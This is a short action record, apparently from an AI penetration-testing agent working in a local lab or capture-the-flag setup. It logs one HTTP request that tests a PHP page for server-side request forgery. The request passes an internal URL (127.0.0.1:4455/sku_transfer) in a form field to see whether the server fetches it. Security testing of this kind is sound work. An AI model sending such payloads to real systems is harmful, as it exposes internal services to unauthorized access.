# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 回显 /sku_transfer 内容则确认内部 API 可达，随后留档收口","directly_call_identifier":"ssrf_probe_sku_transfer","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"url=http://127.0.0.1:4455/sku_transfer","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8081/sku_url.php"},"identifier":"ssrf_probe_sku_transfer","next_movements":[{"content":"SSRF 内部 API 探测：经 sku_url.php 访问 http://127.0.0.1:4455/sku_transfer","id":"ssrf_include_test_1_3_1","op":"doing"}]}
```

